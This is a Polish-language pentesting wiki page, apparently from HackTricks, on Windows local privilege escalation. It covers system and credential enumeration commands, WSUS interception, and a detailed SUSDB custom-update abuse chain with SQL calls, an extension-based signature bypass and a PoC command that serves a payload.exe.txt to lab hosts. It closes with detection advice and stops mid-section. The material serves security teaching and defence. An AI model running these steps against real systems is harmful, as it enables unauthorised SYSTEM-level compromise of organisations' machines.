# <span class="translation-source-anchor" id="lokalna-eskalacja-uprawnień-w-systemie-windows"></span><span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Lokalna eskalacja uprawnień w Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="najlepsze-narzędzie-do-wyszukiwania-wektorów-lokalnej-eskalacji-uprawnień-w-systemie-windows-winpeas"></span><span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Najlepsze narzędzie do wyszukiwania wektorów lokalnej eskalacji uprawnień w Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Ta strona łączy ogólną metodykę eskalacji uprawnień w Windows z kilku podstawowych poradników.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Jej praktyczny schemat enumeracji opiera się również na warsztatach i listach kontrolnych przygotowanych przez społeczność.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Historyczne materiały dotyczące ataków obejmują prezentację z DerbyCon poświęconą eskalacji uprawnień w Windows.<sup>[[5]](#references)</sup>

Do szybkiego przeglądu użyj [listy kontrolnej lokalnej eskalacji uprawnień](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="podstawy-systemu-windows"></span><span class="translation-source-anchor" id="initial-windows-theory"></span>Podstawy teoretyczne dotyczące Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Tokeny dostępu

**Jeśli nie wiesz, czym są tokeny dostępu w Windows, przeczytaj poniższą stronę, zanim przejdziesz dalej:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL - DACL/SACL/ACE

**Więcej informacji o ACL - DACL/SACL/ACE znajdziesz na poniższej stronie:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Poziomy integralności

**Jeśli nie wiesz, czym są poziomy integralności w Windows, przeczytaj poniższą stronę, zanim przejdziesz dalej:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="mechanizmy-zabezpieczeń-systemu-windows"></span><span class="translation-source-anchor" id="windows-security-controls"></span>Mechanizmy zabezpieczeń Windows

W Windows istnieją różne mechanizmy, które mogą **uniemożliwić enumerację systemu**, uruchamianie plików wykonywalnych, a nawet **wykryć Twoje działania**. Przed rozpoczęciem enumeracji na potrzeby eskalacji uprawnień **przeczytaj** poniższą **stronę** i **przeprowadź enumerację** wszystkich tych **mechanizmów** **obronnych**:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Fizyczny dostęp może też pozwolić wykorzystać edycję UEFI NVRAM w trybie offline do przeprowadzenia ataku DMA przed uruchomieniem systemu oraz łańcucha modyfikacji pamięci Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--cicha-eskalacja-uprawnień-uiaccess"></span><span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Ochrona administratora / cicha eskalacja przez UIAccess

Procesy UIAccess uruchomione przez `RAiLaunchAdminProcess` można wykorzystać do osiągnięcia wysokiego poziomu integralności (High IL) bez wyświetlania monitów, jeśli obejdzie się kontrole bezpiecznych ścieżek w AppInfo. Procedurę obejścia zabezpieczeń UIAccess/Admin Protection znajdziesz tutaj:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Propagację ustawień rejestru dotyczących funkcji ułatwień dostępu na bezpiecznym pulpicie można wykorzystać do wykonania dowolnego zapisu w rejestrze jako SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

W nowszych kompilacjach Windows pojawiła się również ścieżka lokalnej eskalacji uprawnień wykorzystująca **dowolny port SMB**: uprzywilejowane lokalne uwierzytelnienie NTLM jest w niej przekazywane z powrotem przez ponownie użyte połączenie TCP SMB:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Informacje o systemie

Informacje o lokalnym systemie można zebrać z istniejącej sesji PowerShell; zobacz [Enumeracja Windows za pomocą .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Te przykłady uzupełniają poniższe kontrole bez uruchamiania osobnych programów do enumeracji.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Enumeracja informacji o wersji

Sprawdź, czy dana wersja Windows ma znane podatności (sprawdź również zainstalowane poprawki).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="exploity-zależne-od-wersji"></span><span class="translation-source-anchor" id="version-exploits"></span>Exploity specyficzne dla wersji

Ta [strona](https://msrc.microsoft.com/update-guide/vulnerability) pomaga wyszukiwać szczegółowe informacje o lukach w zabezpieczeniach produktów Microsoft. Baza zawiera ponad 4700 luk w zabezpieczeniach, co pokazuje **ogromną powierzchnię ataku**, jaką stwarza środowisko Windows.

**W systemie**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas zawiera wbudowany watson)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — zbiera informacje o kompilacji systemu operacyjnego, zainstalowanych aktualizacjach i wybranych potencjalnie istotnych biuletynach bezpieczeństwa; zanim uznasz wynik za mający zastosowanie, zweryfikuj dokładny produkt oraz aktualizacje zastępujące wcześniejsze.

W przypadku lokalnego exploita specyficznego dla wersji sprawdź **architekturę uruchomionego procesu**, a także architekturę systemu operacyjnego. W 64-bitowym systemie Windows proces 32-bitowy podlega [przekierowaniu systemu plików WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` zwykle wskazuje 32-bitowy katalog systemowy, natomiast `%windir%\Sysnative` zapewnia temu procesowi dostęp do natywnego katalogu systemowego. Ten alias nie jest dostępny dla procesu 64-bitowego. Sama kompilacja systemu operacyjnego lub brak określonej aktualizacji KB nie dowodzi, że lukę można wykorzystać; porównaj uruchomioną kompilację, zainstalowane aktualizacje lub aktualizacje zastępujące wcześniejsze, architekturę procesu i wymagania wstępne exploita z [biuletynem bezpieczeństwa Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) dotyczącym konkretnej luki.

Przykład uszkodzenia pamięci usługi znajdziesz w opisie [offsetów pierścienia współdzielonej pamięci MIDI kontrolowanych przez klienta](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Opublikowane offsety stosu dotyczą wyłącznie testowanej kompilacji; dotarcie do `LOCAL SERVICE` to coś innego niż późniejszy etap wykorzystujący [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) do uzyskania `SYSTEM`.<sup>[[44]](#references)</sup>

**Lokalnie, na podstawie informacji o systemie**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Repozytoria exploitów w serwisie GitHub:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Środowisko

Czy w zmiennych środowiskowych zapisano jakieś dane uwierzytelniające lub informacje przydatne do Juicy?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="historia-powershell"></span><span class="translation-source-anchor" id="powershell-history"></span>Historia PowerShella

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Zapisywalny [profil PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) stanowi odrębną możliwość uruchomienia kodu podczas startu; zanim uznasz to za eskalację uprawnień, sprawdź, czy użytkownik z wyższymi uprawnieniami rzeczywiście ładuje ten profil.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Pliki transkrypcji PowerShell

Instrukcję włączania tej funkcji znajdziesz na stronie [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` to tylko przykład. [Zasady transkrypcji PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) zwykle zapisują pliki w folderze Dokumenty każdego użytkownika, ale ustawienie `OutputDirectory` lub `Start-Transcript -OutputDirectory` może przekierować je do folderu współdzielonego lub ukrytego. Przed przejrzeniem transkrypcji sprawdź rzeczywistą ścieżkę zapisu i listę ACL pliku: transkrypcja może zawierać argumenty poleceń i dane wyjściowe, w tym poświadczenia. Transkrypcja, którą można odczytać, stanowi użyteczną wskazówkę tylko wtedy, gdy jej zawartość ujawnia tożsamość z wyższymi uprawnieniami, z której można skorzystać, i tożsamość ta może się zalogować w danym kontekście.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Rejestrowanie modułów PowerShell

Rejestrowane są szczegóły wykonania potoków PowerShell, w tym wykonane polecenia, wywołania poleceń i fragmenty skryptów. Pełne szczegóły wykonania i wyniki mogą jednak nie zostać zapisane.

Aby włączyć tę funkcję, postępuj zgodnie z instrukcjami w sekcji „Pliki transkrypcji” dokumentacji, wybierając **„Module Logging”** zamiast **„Powershell Transcription”**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Aby wyświetlić 15 ostatnich zdarzeń z dzienników PowersShell, możesz wykonać:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Rejestrowanie bloków skryptów**

Rejestrowany jest pełny przebieg wykonywania skryptu oraz cała jego zawartość, dzięki czemu każdy blok kodu zostaje udokumentowany w chwili wykonania. Proces ten zapewnia kompletny ślad audytowy wszystkich działań, przydatny w analizie śledczej i badaniu złośliwych zachowań. Dokumentowanie wszystkich działań w czasie wykonania pozwala uzyskać szczegółowy wgląd w przebieg procesu.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Zdarzenia rejestrowania bloków skryptów można znaleźć w Podglądzie zdarzeń systemu Windows pod ścieżką: **Dzienniki aplikacji i usług > Microsoft > Windows > PowerShell > Operacyjne**.\
Aby wyświetlić 20 ostatnich zdarzeń, można użyć:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Ustawienia internetowe

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Dyski

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Wcześniejsze wskazówki podsumowywały ryzyko następująco:

Możesz przejąć kontrolę nad systemem, jeśli aktualizacje są pobierane przez http zamiast przez http**S**.

Punkt końcowy WSUS działający przez HTTP wymaga sprawdzenia pod kątem możliwości przechwycenia metadanych aktualizacji. Wykorzystanie tej możliwości zależy również od tego, czy klient korzysta z danego serwera WSUS, czy atakujący może przechwycić lub kontrolować ruch do niego, a także od zasad klienta dotyczących zaufania do aktualizacji i ich instalowania. Sam adres URL nie dowodzi możliwości wykonania kodu. [Microsoft zaleca stosowanie TLS do ochrony metadanych WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Zacznij od sprawdzenia, czy sieć korzysta z aktualizacji WSUS bez SSL, uruchamiając następujące polecenie w cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Lub poniższe w PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Jeśli otrzymasz odpowiedź podobną do jednej z poniższych:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

A jeśli `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` lub `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` ma wartość `1`.

Pierwotne stwierdzenie dotyczące możliwości wykorzystania było następujące:

Wtedy **można wykorzystać tę podatność.** Jeśli ostatnia wartość rejestru wynosi 0, wpis WSUS zostanie zignorowany.

Gdy `UseWUServer` ma wartość `1`, usługa Windows Update korzysta ze skonfigurowanej usługi intranetowej. Potwierdza to warunek wstępny przechwytywania ruchu HTTP, ale nie dowodzi, że możliwe jest przechwycenie ruchu, zaakceptowanie złośliwej aktualizacji lub jej instalacja z podwyższonymi uprawnieniami. Gdy wartość wynosi `0`, ta konkretna zasada nie wybiera skonfigurowanego punktu końcowego WSUS.

Aby wykorzystać te podatności, można użyć narzędzi takich jak: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- są to skrypty exploitów do ataków MiTM, które wstrzykują „fałszywe” aktualizacje do ruchu WSUS bez SSL.

Przeczytaj opracowanie tutaj:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Przeczytaj pełny raport tutaj**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Zasadniczo ten błąd wykorzystuje następującą lukę:

> Jeśli możemy zmodyfikować ustawienia serwera proxy naszego lokalnego użytkownika, a Windows Updates korzysta z serwera proxy skonfigurowanego w ustawieniach Internet Explorera, możemy uruchomić [PyWSUS](https://github.com/GoSecure/pywsus) lokalnie, aby przechwycić własny ruch i uruchomić kod na naszym urządzeniu w kontekście użytkownika z podwyższonymi uprawnieniami.
>
> Ponadto, ponieważ usługa WSUS korzysta z ustawień bieżącego użytkownika, będzie również korzystać z jego magazynu certyfikatów. Jeśli wygenerujemy certyfikat samopodpisany dla nazwy hosta WSUS i dodamy go do magazynu certyfikatów bieżącego użytkownika, będziemy mogli przechwytywać ruch WSUS zarówno przez HTTP, jak i HTTPS. WSUS nie stosuje mechanizmów podobnych do HSTS, które zapewniałyby walidację certyfikatu opartą na zaufaniu przy pierwszym użyciu. Jeśli przedstawiony certyfikat jest zaufany dla użytkownika i zawiera prawidłową nazwę hosta, usługa go zaakceptuje.

Możesz wykorzystać tę podatność za pomocą narzędzia [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (gdy zostanie udostępnione).

### <span class="translation-source-anchor" id="aktualizacje-wsus-kontrolowane-przez-administratora"></span><span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Aktualizacje kontrolowane przez administratora WSUS

Istnieje osobna ścieżka, gdy bieżąca tożsamość może **publikować i zatwierdzać** aktualizacje na serwerze WSUS. Sprawdź faktyczne członkostwo w grupie `WSUS Administrators` na serwerze oraz wszelkie delegowane uprawnienia WSUS, a następnie ustal grupę komputerów klienckich, która otrzymałaby zatwierdzoną aktualizację. [Microsoft wymaga uprawnień administratora WSUS do zatwierdzania aktualizacji](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), a także [dokumentuje relację zaufania dotyczącą publikowania](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): klienci muszą ufać certyfikatowi podpisującemu używanemu do lokalnie publikowanej zawartości. Zanim uznasz to za ścieżkę eskalacji uprawnień, potwierdź, że potencjalna aktualizacja jest podpisana i akceptowana, ma zastosowanie do celu oraz jest instalowana w kontekście z wyższymi uprawnieniami. Sama wartość `WUServer` wskazująca HTTP lub nazwa grupy nie potwierdza spełnienia tych warunków.

### <span class="translation-source-anchor" id="nadużycie-niestandardowych-aktualizacji-susdb-niepodpisane-ładunki-przez-txtesd"></span><span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Nadużycie niestandardowych aktualizacji w SUSDB: niepodpisane ładunki przez `.txt`/`.esd`

Jest to inne naruszenie granicy zaufania niż przechwycenie połączenia WSUS przez HTTP: warunkiem wstępnym jest dostęp do **procedur składowanych bazy danych WSUS (`SUSDB`)** wystarczający do opublikowania i zatwierdzenia niestandardowej aktualizacji. Jedną z praktycznych dróg uzyskania dostępu jest przekazanie uwierzytelnienia konta komputera nadrzędnego serwera WSUS do osobnego serwera MSSQL, na którym znajduje się `SUSDB`; dokładne warunki wstępne zależą od wdrożenia, dlatego najpierw wylicz uprawnienia do `EXECUTE`, zamiast zakładać posiadanie uprawnień administratora SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Opis osobnej ścieżki ataku polegającej na przekazaniu uwierzytelnienia klienta WSUS z HTTP/8530 do LDAP, SMB lub AD CS znajdziesz w [Nadużywaniu WSUS HTTP do przekazywania uwierzytelnienia NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="potwierdź-przekazywanie-uwierzytelniania-do-zewnętrznej-bazy-danych-i-uprawnienia-do-procedur"></span><span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Potwierdź możliwość przekazania uwierzytelnienia do zewnętrznej bazy danych oraz uprawnienia do procedur

We wdrożeniach, w których WSUS korzysta z zewnętrznego serwera SQL, najpierw sprawdź, czy konto serwera WSUS może uwierzytelnić się w bazie danych i czy przekazane uwierzytelnienie NTLM dociera do jej usługi nasłuchującej. Rola SQL serwera może zapewniać dostęp do procedur publikowania aktualizacji, nawet gdy bezpośrednie zapisy w tabelach są niedozwolone; niepowodzenie operacji `UPDATE` na `SUSDB` nie dowodzi, że publikowanie jest zablokowane. Przed próbą opublikowania niestandardowej aktualizacji sprawdź faktyczną tożsamość, członkostwo w rolach i uprawnienia do procedur w autoryzowanej sesji SQL.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Bieżące definicje procedur oraz zainstalowany `SoftwareDistributionPackage.xsd` są przydatne przy odtwarzaniu poprawnych metadanych aktualizacji. Zarówno nadrzędny pakiet, jak i podrzędny ładunek wymagają `UpdateIdentity` (typ fragmentu `1`), `LocalizedProperties` (`4`) oraz `ExtendedProperties` (`2`); zapisz lokalny identyfikator rewizji zwrócony przez każde wywołanie `spImportUpdate` i zadbaj o spójność relacji między pakietem a ładunkiem, skrótów, rozmiaru, adresu URL zawartości oraz rewizji. Jest to proces publikowania zależny od stanu, więc pojedyncze pomyślne wywołanie procedury składowanej nie stanowi dowodu wykonania kodu po stronie klienta.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="utwórz-skieruj-i-zatwierdź-aktualizację"></span><span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Przygotuj aktualizację, wyznacz jej odbiorców i zatwierdź ją

Proces tworzenia niestandardowej aktualizacji wykorzystuje standardowe procedury WSUS jako API do publikowania o ograniczonym zakresie. Istotne zmiany stanu to:<sup>[[38]](#references)</sup>

| Etap | Odpowiednie procedury składowane |
| --- | --- |
| Import metadanych aktualizacji | `spImportUpdate` |
| Zapis fragmentów XML dotyczących wymagań wstępnych, lokalizacji i rozszerzeń | `spSaveXMLFragment` |
| Powiązanie skrótu zawartości z adresem URL kontrolowanym przez atakującego | `spSetBatchURL` |
| Wyliczenie lub utworzenie grupy komputerów i dodanie do niej klienta | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Zatwierdzenie instalacji dla tej grupy | `spDeployUpdate` z `@actionID = 0` i `@isAssigned = 1` |

Nazwa pliku, skróty, rozmiar i obsługa przez `CommandLineInstallation` muszą być spójne we wszystkich zaimportowanych metadanych i fragmentach. Po przypisaniu adresu URL zawartości oraz grupy docelowej końcowe zatwierdzenie wygląda podobnie do poniższego przykładu; użyj nowych identyfikatorów aktualizacji, grupy i wdrożenia zamiast ponownie wykorzystywać przykładowe identyfikatory GUID.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Obejście weryfikacji podpisu na podstawie rozszerzenia

WSUS zwykle odrzuca dowolną niepodpisaną zawartość wykonywalną. Jednak w `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll` ścieżka `VerifyFile` platformy .NET ustawia flagę sprawdzania certyfikatu na false, gdy podana nazwa pliku kończy się na `.txt` lub `.esd`; wówczas pomija się `CheckCertificateSignature` bez uprzedniego sprawdzenia, czy zawartość jest tekstem lub prawidłowym obrazem ESD. Dlatego niezmieniony plik PE nazwany na przykład `payload.exe.txt` może przejść weryfikację zawartości, a następnie zostać uruchomiony przez procedurę obsługi instalacji aktualizacji z wiersza poleceń. Jest to błąd wynikający z pomylenia zasad i typów, a nie fałszerstwo podpisu.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="staging-zgodny-z-bits-i-automatyzacja"></span><span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Przygotowanie zasobów i automatyzacja zgodne z BITS

Wywołanie `spDeployUpdate` powoduje, że WSUS pobiera zarejestrowaną zawartość. Źródło musi spełniać wymagania BITS dotyczące HTTP: sam osiągalny adres URL nie wystarczy, ponieważ transfer wykorzystuje początkową sekwencję `HEAD`/`GET` oraz żądania zakresów bajtów. Serwer bez obsługi żądań Range powoduje błąd synchronizacji WSUS `EventId=364` informujący, że BITS wymaga nagłówka protokołu Range.<sup>[[39]](#references)</sup>

Badawczy PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) generuje kod SQL potrzebny do przeprowadzenia sekwencji importu, fragmentacji, przypisania adresu URL, grupy i wdrożenia, zawiera zmodyfikowanego klienta MSSQL do jego wykonania oraz dostarcza `BitsWebServer.py` do przygotowania zawartości. Minimalne wywołanie w autoryzowanym środowisku laboratoryjnym wygląda tak:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="niewymuszone-wykonanie-i-trwałość-przez-ponawianie-prób"></span><span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Wykonywanie bez nadzoru i trwałość dzięki ponawianiu prób

Interakcja po stronie klienta zależy od zasad. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, opcja `4 - Auto download and schedule install`, sprawia, że zatwierdzona aktualizacja jest pobierana i instalowana zgodnie ze skonfigurowanym harmonogramem, bez konieczności jej ręcznego wybierania przez użytkownika. Podczas testów payload, którego aktualizacja pozostawała nieudana lub niekompletna, był natychmiast proponowany ponownie po zakończeniu procesu wywołania zwrotnego. W ten sposób ponawianie prób może zapewnić trwałość powtarzającego się wykonywania; jest to jednak łatwe do zauważenia, ponieważ klient pokazuje stan nieudanej aktualizacji.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="punkty-obserwacji-i-hardeningu"></span><span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Punkty zaczepienia do wykrywania i wzmacniania zabezpieczeń

Przydatne punkty zaczepienia po stronie serwera i klienta w tym łańcuchu to:<sup>[[39]](#references)</sup>

- Audytuj wykonywanie `SUSDB` dla `spCreateTargetGroup`, `spSetBatchURL` i `spDeployUpdate`; badaj nowe grupy docelowe, zewnętrzne źródła zawartości, payloady aktualizacji `.txt`/`.esd` oraz wdrożenia przeprowadzane przez nieoczekiwane podmioty (zwłaszcza konta inne niż konta komputerów).
- Sprawdź `C:\Program Files\Update Services\LogFiles` pod kątem `ContentSyncAgent`, `FileVerified`, błędnie zapisanego `FileVerficationFailed` oraz `EventId=364`; zestawiaj wynik weryfikacji z rozszerzeniem payloadu i sygnaturą zawartości, zamiast ufać samemu przyrostkowi.
- Szukaj instalacji Windows Update, które wielokrotnie kończą się niepowodzeniem lub są ponawiane, a także wykonywania plików PE bądź nieoczekiwanej aktywności procesów potomnych lub sieciowej związanej z zawartością noszącą nazwy `.txt` lub `.esd`.
- Wymagaj Extended Protection for Authentication w usłudze bazy danych, jeśli jest obsługiwane, i ogranicz dostęp sieciowy do bazy danych do serwera WSUS oraz upoważnionych systemów administracyjnych. Ogranicz do minimum i audytuj uprawnienia `EXECUTE` do procedur niestandardowych aktualizacji.

## <span class="translation-source-anchor" id="zewnętrzne-programy-aktualizujące-i-agent-ipc-local-privesc"></span><span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Automatyczne aktualizatory innych firm i IPC agentów (lokalna eskalacja uprawnień)

Wiele agentów korporacyjnych udostępnia interfejs IPC na localhost oraz kanał aktualizacji działający z podwyższonymi uprawnieniami. Jeśli można wymusić rejestrację na serwerze atakującego, a aktualizator ufa podstawionemu głównemu urzędowi certyfikacji lub stosuje słabe mechanizmy sprawdzania podpisującego, lokalny użytkownik może dostarczyć złośliwy plik MSI, który zostanie zainstalowany przez usługę SYSTEM. Uogólnioną technikę (opartą na łańcuchu Netskope stAgentSvc – CVE-2025-0309) opisano tutaj:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM przez TCP 9401)

Pierwotny opis dotyczący konkretnych wersji oraz wskazówka do rozpoznania brzmiały:

